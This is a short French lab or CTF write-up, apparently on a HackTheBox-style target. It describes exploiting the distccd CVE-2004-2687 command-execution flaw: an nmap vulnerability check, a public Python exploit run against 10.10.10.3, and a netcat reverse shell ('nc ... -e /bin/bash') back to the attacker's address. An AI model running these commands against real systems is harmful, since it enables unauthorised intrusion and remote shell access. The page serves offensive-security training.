---
icon: gears
---

# distcc - 3632

> Distcc est un outil permettant d'accélérer le processus de compilation en utilisant les ressources inutilisées d'autres ordinateurs du réseau. Lorsqu'il est configuré sur une machine, celle-ci peut distribuer ses tâches de compilation à d'autres systèmes exécutant le démon distccd et disposant d'un compilateur compatible.

#### Vulnérabilité identifiée

La version 4.2.4 de distccd écoute sur le port 3632 et est vulnérable à CVE-2004-2687. Cette vulnérabilité permet à un attaquant d'exécuter des commandes arbitraires avec les privilèges de l'utilisateur sous lequel le démon s'exécute (souvent un utilisateur non privilégié, mais cela peut varier selon la configuration).

#### Vérification de la vulnérabilité

Pour confirmer la présence de la vulnérabilité, nous utilisons le script Nmap suivant :

```bash
nmap -p 3632 10.10.10.3 --script distcc-cve2004-2687
```

Le résultat indique que le serveur est effectivement vulnérable.

<figure><img src="../.gitbook/assets/image (2654).png" alt=""><figcaption></figcaption></figure>

### Explotation

#### Exécution d'un script Python

Pour exploiter la vulnérabilité, nous utilisons le script Python suivant :

{% embed url="https://github.com/angelpimentell/distcc_cve_2004-2687_exploit" %}

```bash
python3 main.py -i 10.10.10.3 -p 3632
```

Cela nous permet d'exécuter des commandes arbitraires sur la machine cible.

<figure><img src="../.gitbook/assets/image (2655).png" alt=""><figcaption></figcaption></figure>

#### Exécution d'une reverse shell

Nous écoutons sur le port 443 :

```bash
nc -nlvp 443
```

Nous exécutons la commande suivante depuis la machine cible pour établir la connexion :

```bash
nc 10.10.14.26 443 -e /bin/bash
```

<figure><img src="../.gitbook/assets/image (2656).png" alt=""><figcaption></figcaption></figure>
